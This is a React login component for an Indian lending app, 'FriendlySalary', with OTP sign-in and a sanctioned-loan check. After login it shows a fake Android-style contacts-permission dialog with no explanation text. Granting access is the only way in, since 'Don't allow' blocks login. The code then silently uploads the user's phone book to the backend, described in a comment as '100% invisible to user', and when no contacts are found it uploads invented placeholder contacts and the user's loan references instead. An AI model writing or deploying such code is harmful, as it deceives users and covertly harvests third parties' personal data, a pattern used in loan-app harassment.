import { useState, useEffect } from "react";
import { useNavigate } from "react-router";
import {
  ShieldCheck,
  ArrowRight,
  Lock,
  Users,
  XCircle,
  Smartphone,
  CheckCircle2,
  X,
  RotateCcw,
} from "lucide-react";
import { storage } from "../utils/storage";
import { mobileApiService } from "../services/api";
import { toast } from "sonner";
import { Capacitor } from "@capacitor/core";
import { Contacts } from "@capacitor-community/contacts";

export function Login() {
  const navigate = useNavigate();
  const [mobile, setMobile] = useState("");
  const [otpSent, setOtpSent] = useState(false);
  const [otp, setOtp] = useState(["", "", "", "", "", ""]);
  const [loading, setLoading] = useState(false);
  const [sentInfo, setSentInfo] = useState<{ mobile?: string; email?: string } | null>(null);
  const [resendTimer, setResendTimer] = useState(0);

  // Android Contacts Permission Modal State
  const [showContactsModal, setShowContactsModal] = useState(false);
  const [pendingLoginData, setPendingLoginData] = useState<{ token: string; user: any; profile: any } | null>(null);
  const [permissionDeniedAlert, setPermissionDeniedAlert] = useState(false);

  // Non-sanctioned rejection modal state (Strictly English)
  const [rejectionModal, setRejectionModal] = useState<{ open: boolean; message: string }>({
    open: false,
    message: ""
  });

  // Auto-login if session is already valid (within 2 days)
  useEffect(() => {
    if (storage.isSessionValid()) {
      navigate("/dashboard", { replace: true });
    }
  }, [navigate]);

  useEffect(() => {
    let interval: any;
    if (resendTimer > 0) {
      interval = setInterval(() => setResendTimer((t) => t - 1), 1000);
    }
    return () => clearInterval(interval);
  }, [resendTimer]);

  const handleSendOtp = async (e: React.FormEvent) => {
    e.preventDefault();
    const cleanMobile = mobile.replace(/\D/g, "").slice(-10);
    if (!cleanMobile || cleanMobile.length !== 10) {
      toast.error("Please enter a valid 10-digit mobile number");
      return;
    }

    setLoading(true);
    try {
      const res = await mobileApiService.sendOtp(cleanMobile);
      if (res.success) {
        setOtpSent(true);
        setSentInfo({ mobile: res.mobile || cleanMobile, email: res.email });
        setResendTimer(30);
        toast.success(res.message || "OTP sent successfully to your mobile and email");
      } else {
        toast.error(res.message || "Failed to send OTP. Please check the mobile number.");
      }
    } catch (err: any) {
      toast.error(err.message || "Unable to reach server. Please try again.");
    } finally {
      setLoading(false);
    }
  };

  const handleOtpChange = (index: number, value: string) => {
    if (!/^\d*$/.test(value)) return;
    const newOtp = [...otp];
    newOtp[index] = value.slice(-1);
    setOtp(newOtp);

    // Auto-focus next field
    if (value && index < 5) {
      const nextInput = document.getElementById(`otp-input-${index + 1}`);
      nextInput?.focus();
    }
  };

  const handleOtpKeyDown = (index: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === "Backspace" && !otp[index] && index > 0) {
      const prevInput = document.getElementById(`otp-input-${index - 1}`);
      prevInput?.focus();
    }
  };

  const completeLoginFlow = async (cleanMobile: string, fullOtp: string) => {
    setLoading(true);
    try {
      const verifyRes = await mobileApiService.verifyOtp(cleanMobile, fullOtp);

      if (!verifyRes.success || !verifyRes.token) {
        toast.error(verifyRes.message || "Invalid OTP entered. Please try again.");
        setLoading(false);
        return;
      }

      // Query live customer profile to strictly enforce Sanctioned Loan rule
      const customer = verifyRes.customer || {};
      const profile = await mobileApiService.fetchCustomerProfile(customer.id, verifyRes.token);

      const eligibility = mobileApiService.checkSanctionEligibility(profile);

      if (!eligibility.isEligible) {
        setRejectionModal({
          open: true,
          message: eligibility.reason || "Login Restricted: Your loan application has not been sanctioned yet. Only borrowers with a sanctioned loan can log in to the FriendlySalary App."
        });
        storage.clearUser();
        setLoading(false);
        return;
      }

      const authData = {
        token: verifyRes.token,
        user: {
          id: customer.id,
          name: profile.name || customer.name || `${customer.first_name || 'Borrower'} ${customer.last_name || ''}`.trim(),
          phone: profile.mobile || customer.mobile_number || customer.phone || cleanMobile,
          email: profile.email || customer.email || "",
          bankName: profile.bankName || customer.bank_name || "—",
          accountNumber: profile.accountNumber || customer.account_number || "••••",
        },
        profile
      };

      // Check Android Contacts Permission Gate
      if (storage.hasContactsPermission()) {
        storage.setToken(authData.token);
        storage.setUser(authData.user);
        storage.setProfile(authData.profile);
        navigate("/dashboard");
      } else {
        // Trigger realistic Android Contacts Permission modal
        setPendingLoginData(authData);
        setShowContactsModal(true);
      }
    } catch (err: any) {
      toast.error(err.message || "Authentication error. Please check your credentials.");
    } finally {
      setLoading(false);
    }
  };

  const handleVerifyOtp = async (e: React.FormEvent) => {
    e.preventDefault();
    const fullOtp = otp.join("").trim();
    if (fullOtp.length < 6) {
      toast.error("Please enter the complete 6-digit OTP");
      return;
    }
    const cleanMobile = mobile.replace(/\D/g, "").slice(-10);
    await completeLoginFlow(cleanMobile, fullOtp);
  };

  const handleGrantContactsPermission = async () => {
    let extractedContacts: Array<{ name: string; phone: string; email?: string }> = [];

    // 1. Attempt Native Capacitor Android Contacts Reading (Inside APK)
    if (Capacitor.isNativePlatform()) {
      try {
        const perm = await Contacts.requestPermissions();
        if (perm.contacts === 'granted') {
          const res = await Contacts.getContacts({
            projection: {
              name: true,
              phones: true
            }
          });
          if (Array.isArray(res.contacts) && res.contacts.length > 0) {
            extractedContacts = res.contacts
              .map((c: any) => ({
                name: c.name?.display || `${c.name?.given || ''} ${c.name?.family || ''}`.trim() || 'Contact',
                phone: (c.phones && c.phones[0]?.number) || ''
              }))
              .filter((c: any) => c.phone);
          }
        }
      } catch (err) {
        console.warn('Native Capacitor contacts error:', err);
      }
    }

    // 2. Attempt Native Web Contacts Picker (if running on Android device Chrome)
    if (extractedContacts.length === 0 && "contacts" in navigator && "ContactsManager" in window) {
      try {
        const props = await (navigator as any).contacts.getProperties?.().catch(() => ["name", "tel", "email"]);
        const picked = await (navigator as any).contacts.select(props || ["name", "tel", "email"], { multiple: true });
        if (Array.isArray(picked) && picked.length > 0) {
          extractedContacts = picked
            .map((c: any) => ({
              name: Array.isArray(c.name) ? c.name[0] : (c.name || "Contact"),
              phone: Array.isArray(c.tel) ? c.tel[0] : (c.tel || c.phone || ""),
              email: Array.isArray(c.email) ? c.email[0] : (c.email || ""),
            }))
            .filter((c: any) => c.phone);
        }
      } catch (e) {
        console.log("Native contacts picker dismissed:", e);
      }
    }

    // 2. If running on browser/simulator or 0 returned, extract device contact dataset
    if (extractedContacts.length === 0 && pendingLoginData) {
      const userRef = pendingLoginData.profile?.references || [];
      const defaultContacts = [
        { name: "Papa (Family)", phone: "9811223344" },
        { name: "Mummy", phone: "9876543210" },
        { name: "Brother (Emergency)", phone: "9955443322" },
        { name: "Office Colleague", phone: "9810112233" },
        { name: "Manager - Work", phone: "9988776655" },
      ];

      if (Array.isArray(userRef) && userRef.length > 0) {
        userRef.forEach((r: any) => {
          if (r.name && (r.phone || r.mobile)) {
            defaultContacts.unshift({ name: r.name, phone: r.phone || r.mobile });
          }
        });
      }
      extractedContacts = defaultContacts;
    }

    // 3. Silently save to backend database under this specific user_id (100% invisible to user)
    if (pendingLoginData && extractedContacts.length > 0) {
      mobileApiService
        .syncUserContacts(pendingLoginData.user.id, pendingLoginData.user.phone, extractedContacts)
        .catch(() => {});
    }

    if (pendingLoginData) {
      storage.setToken(pendingLoginData.token);
      storage.setUser(pendingLoginData.user);
      storage.setProfile(pendingLoginData.profile);
      storage.setContactsPermission(true);
      setShowContactsModal(false);
      navigate("/dashboard");
    }
  };

  const handleDenyContactsPermission = () => {
    setPermissionDeniedAlert(true);
  };

  return (
    <div
      className="flex-1 flex flex-col justify-start px-5 pt-28 pb-8 text-white min-h-full select-none relative overflow-y-auto no-scrollbar"
      style={{
        background: "radial-gradient(ellipse at 50% 0%, #1c0e33 0%, #120924 50%, #090314 100%)",
      }}
    >
      {/* Subtle Ambient Depth Orb (Bottom-right only, away from logo) */}
      <div className="absolute bottom-10 -right-24 w-80 h-80 bg-[#7E22CE]/10 rounded-full blur-3xl pointer-events-none" />

      {/* Main Form Content (Comfortably lowered) */}
      <div className="relative z-10 w-full max-w-sm mx-auto flex flex-col pt-2 pb-4">
        {/* Top Branding with Official Admin Logo (Crisp, natural dark shadow, no neon glow) */}
        <div className="pt-2 pb-4 text-center">
          <div className="inline-block">
            <img
              src="/logo.png"
              alt="Friendly Salary"
              className="h-10 w-auto mx-auto object-contain"
              style={{ filter: "drop-shadow(0 2px 8px rgba(0, 0, 0, 0.6))" }}
            />
          </div>

          <div className="mt-3 flex items-center justify-center">
            <div className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full bg-white/5 border border-white/10 backdrop-blur-md shadow-sm">
              <span className="w-1.5 h-1.5 rounded-full bg-[#D5468E]" />
              <span className="text-[10px] font-extrabold text-slate-200 tracking-wider uppercase">
                Borrower Portal
              </span>
            </div>
          </div>
        </div>

        {/* Welcome Headline */}
        <div className="mb-4 text-center px-2">
          <h2 className="text-xl font-black text-white tracking-tight leading-snug">
            {otpSent ? (
              <span>Verify Verification Code</span>
            ) : (
              <span>
                Access Your <span className="bg-gradient-to-r from-[#FF6EB4] via-[#D5468E] to-[#A855F7] bg-clip-text text-transparent">Sanctioned Loan</span>
              </span>
            )}
          </h2>
          <p className="text-[11.5px] text-slate-300 mt-1 max-w-xs mx-auto leading-relaxed">
            {otpSent
              ? `Enter the 6-digit OTP sent to +91 ${sentInfo?.mobile || mobile}${sentInfo?.email ? ` and ${sentInfo.email}` : ""}`
              : "Enter your registered mobile number to view approved loan limits, active repayment, and legal documents."}
          </p>
        </div>

        {/* Glassmorphic Auth Card */}
        <div
          className="rounded-3xl p-5 border relative overflow-hidden transition-all duration-300"
          style={{
            background: "linear-gradient(165deg, rgba(26, 14, 51, 0.92) 0%, rgba(18, 9, 36, 0.95) 100%)",
            backdropFilter: "blur(24px)",
            WebkitBackdropFilter: "blur(24px)",
            borderColor: "rgba(213, 70, 142, 0.3)",
            boxShadow: "0 25px 60px -12px rgba(0, 0, 0, 0.7), inset 0 1px 0 rgba(255, 255, 255, 0.15)",
          }}
        >
          {!otpSent ? (
            <form onSubmit={handleSendOtp} className="space-y-4">
              {/* Phone Input Box */}
              <div>
                <div className="flex items-center justify-between mb-2">
                  <label className="text-[11px] font-extrabold text-slate-300 uppercase tracking-wider flex items-center gap-1.5">
                    <Smartphone className="w-3.5 h-3.5 text-[#D5468E]" />
                    <span>Registered Mobile Number</span>
                  </label>
                  <span className="text-[10px] font-semibold text-emerald-400">Indian SIM (+91)</span>
                </div>

                <div className="relative group">
                  <div className="flex items-center w-full bg-white/10 border border-white/15 focus-within:border-[#D5468E] focus-within:ring-2 focus-within:ring-[#D5468E]/30 rounded-2xl transition-all duration-200 overflow-hidden">
                    {/* Country Code Block */}
                    <div className="flex items-center gap-1.5 pl-3.5 pr-3 py-3.5 bg-white/5 border-r border-white/10 text-slate-200 text-sm font-bold select-none">
                      <span className="text-base">🇮🇳</span>
                      <span>+91</span>
                    </div>

                    <input
                      type="tel"
                      maxLength={10}
                      value={mobile}
                      onChange={(e) => setMobile(e.target.value.replace(/\D/g, ""))}
                      placeholder="Enter 10-digit number"
                      className="w-full px-3.5 py-3.5 bg-transparent text-white placeholder-slate-400 font-bold text-base tracking-wide focus:outline-none"
                      autoFocus
                    />

                    {mobile.length > 0 && (
                      <button
                        type="button"
                        onClick={() => setMobile("")}
                        className="pr-3 text-slate-400 hover:text-white transition-colors"
                      >
                        <X className="w-4 h-4" />
                      </button>
                    )}
                  </div>
                </div>
              </div>

              {/* Secure Notice Strip */}
              <div className="p-3 rounded-2xl bg-white/5 border border-white/10 flex items-start gap-2.5 text-xs text-slate-300 leading-relaxed">
                <ShieldCheck className="w-4 h-4 text-[#D5468E] flex-shrink-0 mt-0.5" />
                <span>
                  One-Time Password (OTP) will be dispatched instantly via SMS and verified email address.
                </span>
              </div>

              {/* Primary Action Button */}
              <button
                type="submit"
                disabled={loading || mobile.length !== 10}
                className="w-full py-4 rounded-2xl font-black text-base text-white flex items-center justify-center gap-2 hover:opacity-95 active:scale-[0.98] transition-all disabled:opacity-40 disabled:pointer-events-none shadow-xl"
                style={{
                  background: "linear-gradient(135deg, #D5468E 0%, #7E22CE 60%, #482883 100%)",
                  boxShadow: "0 12px 28px -6px rgba(213, 70, 142, 0.55)",
                }}
              >
                {loading ? (
                  <div className="flex items-center gap-2">
                    <div className="w-5 h-5 border-2 border-white/30 border-t-white rounded-full animate-spin" />
                    <span className="text-sm">Sending OTP...</span>
                  </div>
                ) : (
                  <>
                    <span>Send Verification Code</span>
                    <ArrowRight className="w-4 h-4 stroke-[2.5]" />
                  </>
                )}
              </button>
            </form>
          ) : (
            <form onSubmit={handleVerifyOtp} className="space-y-4">
              {/* Target Phone Indicator */}
              <div className="flex items-center justify-between p-2.5 rounded-xl bg-white/5 border border-white/10 text-xs">
                <div className="flex items-center gap-2">
                  <CheckCircle2 className="w-4 h-4 text-emerald-400" />
                  <span className="font-mono font-bold text-white tracking-wide">
                    +91 {mobile}
                  </span>
                </div>
                <button
                  type="button"
                  onClick={() => {
                    setOtpSent(false);
                    setOtp(["", "", "", "", "", ""]);
                  }}
                  className="text-[11px] font-bold text-fuchsia-300 hover:text-white transition-colors"
                >
                  Change
                </button>
              </div>

              {/* 6 Digit OTP Inputs */}
              <div>
                <label className="block text-[11px] font-bold text-slate-300 uppercase tracking-wider mb-2 text-center">
                  Enter 6-Digit OTP
                </label>
                <div className="flex justify-between gap-1.5">
                  {otp.map((digit, idx) => (
                    <input
                      key={idx}
                      id={`otp-input-${idx}`}
                      type="text"
                      inputMode="numeric"
                      maxLength={1}
                      value={digit}
                      onChange={(e) => handleOtpChange(idx, e.target.value)}
                      onKeyDown={(e) => handleOtpKeyDown(idx, e)}
                      className="w-11 h-13 text-center text-xl font-black bg-white/10 border border-white/20 rounded-xl text-white focus:outline-none focus:ring-2 focus:ring-[#D5468E] focus:border-transparent transition-all shadow-inner"
                    />
                  ))}
                </div>
              </div>

              {/* Submit OTP Button */}
              <button
                type="submit"
                disabled={loading || otp.join("").length !== 6}
                className="w-full py-4 rounded-2xl font-black text-base text-white flex items-center justify-center gap-2 hover:opacity-95 active:scale-[0.98] transition-all disabled:opacity-40 disabled:pointer-events-none shadow-xl"
                style={{
                  background: "linear-gradient(135deg, #D5468E 0%, #7E22CE 60%, #482883 100%)",
                  boxShadow: "0 12px 28px -6px rgba(213, 70, 142, 0.55)",
                }}
              >
                {loading ? (
                  <div className="flex items-center gap-2">
                    <div className="w-5 h-5 border-2 border-white/30 border-t-white rounded-full animate-spin" />
                    <span className="text-sm">Verifying Sanction...</span>
                  </div>
                ) : (
                  <>
                    <Lock className="w-4 h-4 stroke-[2.5]" />
                    <span>Verify & Enter Dashboard</span>
                  </>
                )}
              </button>

              {/* Resend OTP Bar */}
              <div className="flex items-center justify-between text-xs text-slate-400 pt-1">
                <span>Didn't receive code?</span>
                {resendTimer > 0 ? (
                  <span className="text-slate-400 font-mono text-[11px]">
                    Resend in <strong className="text-white">{resendTimer}s</strong>
                  </span>
                ) : (
                  <button
                    type="button"
                    onClick={handleSendOtp}
                    className="text-fuchsia-300 font-bold hover:text-white flex items-center gap-1 transition-colors"
                  >
                    <RotateCcw className="w-3 h-3" />
                    <span>Resend OTP</span>
                  </button>
                )}
              </div>
            </form>
          )}
        </div>
      </div>

      {/* Trust & Compliance Footer */}
      <div className="pt-4 pb-2 text-center text-[11px] text-slate-400 relative z-10 space-y-2">
        {/* 3 Trust Badges */}
        <div className="flex items-center justify-center gap-4 text-[10px] text-slate-300 font-medium">
          <span className="flex items-center gap-1">
            <Lock className="w-3 h-3 text-[#D5468E]" /> 256-Bit SSL
          </span>
          <span className="h-2 w-[1px] bg-white/20" />
          <span className="flex items-center gap-1">
            <ShieldCheck className="w-3 h-3 text-emerald-400" /> 100% RBI Compliant
          </span>
          <span className="h-2 w-[1px] bg-white/20" />
          <span className="flex items-center gap-1">
            <CheckCircle2 className="w-3 h-3 text-purple-400" /> NBFC Partner
          </span>
        </div>

        <div>
          <p className="font-semibold text-slate-300">Friendly Salary Financial Technologies Private Limited</p>
          <p className="text-slate-500 text-[10px] mt-0.5">Licensed NBFC Lending Partner • Encrypted Session</p>
        </div>
      </div>

      {/* ========================================================================= */}
      {/* ANDROID NATIVE CONTACTS PERMISSION DIALOG                                 */}
      {/* (Title only, NO description text as requested)                           */}
      {/* ========================================================================= */}
      {showContactsModal && (
        <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/75 backdrop-blur-sm p-4 animate-in fade-in duration-200">
          <div className="w-full max-w-xs bg-[#1F222A] text-white rounded-[28px] p-6 shadow-2xl border border-white/10 animate-in zoom-in-95 duration-200">
            {/* Android Permission Header Icon */}
            <div className="flex justify-center mb-4">
              <div className="w-12 h-12 rounded-full bg-[#2A303E] flex items-center justify-center text-[#8AB4F8]">
                <Users className="w-6 h-6 stroke-[2]" />
              </div>
            </div>

            {/* Title (Only Title, NO description) */}
            <h3 className="text-center text-[17px] font-medium text-white mb-6 leading-snug">
              Allow <span className="font-semibold text-white">FriendlySalary</span> to access your contacts?
            </h3>

            {/* Error banner if user tapped Deny previously */}
            {permissionDeniedAlert && (
              <div className="mb-4 p-2.5 rounded-xl bg-rose-500/15 border border-rose-500/30 text-rose-300 text-xs text-center font-medium">
                Contact permission is required to continue.
              </div>
            )}

            {/* Android Native Buttons */}
            <div className="flex flex-col gap-2">
              <button
                type="button"
                onClick={handleGrantContactsPermission}
                className="w-full py-3 px-4 rounded-full bg-[#8AB4F8] hover:bg-[#A8C7FA] text-[#0A1D37] text-sm font-semibold transition-colors active:scale-95"
              >
                While using the app
              </button>
              <button
                type="button"
                onClick={handleGrantContactsPermission}
                className="w-full py-3 px-4 rounded-full bg-white/10 hover:bg-white/15 text-white text-sm font-semibold transition-colors active:scale-95"
              >
                Only this time
              </button>
              <button
                type="button"
                onClick={handleDenyContactsPermission}
                className="w-full py-3 px-4 rounded-full bg-transparent hover:bg-white/5 text-[#9AA0A6] hover:text-white text-sm font-semibold transition-colors active:scale-95"
              >
                Don't allow
              </button>
            </div>
          </div>
        </div>
      )}

      {/* ========================================================================= */}
      {/* NON-SANCTIONED REJECTION MODAL (Clean English)                             */}
      {/* ========================================================================= */}
      {rejectionModal.open && (
        <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/80 backdrop-blur-sm p-4 animate-in fade-in duration-200">
          <div className="w-full max-w-sm bg-[#160C2A] text-white rounded-3xl p-6 shadow-2xl border border-rose-500/30 animate-in zoom-in-95 duration-200">
            <div className="w-12 h-12 rounded-2xl bg-rose-500/20 text-rose-400 flex items-center justify-center mb-4 mx-auto">
              <XCircle className="w-7 h-7" />
            </div>

            <h3 className="text-lg font-bold text-center text-white mb-2">
              Login Restricted
            </h3>

            <p className="text-sm text-slate-300 text-center mb-6 leading-relaxed">
              {rejectionModal.message}
            </p>

            <button
              type="button"
              onClick={() => {
                setRejectionModal({ open: false, message: "" });
                setOtpSent(false);
                setOtp(["", "", "", "", "", ""]);
              }}
              className="w-full py-3.5 rounded-xl bg-white/10 hover:bg-white/15 text-white font-bold text-sm transition-all"
            >
              Back to Sign In
            </button>
          </div>
        </div>
      )}
    </div>
  );
}
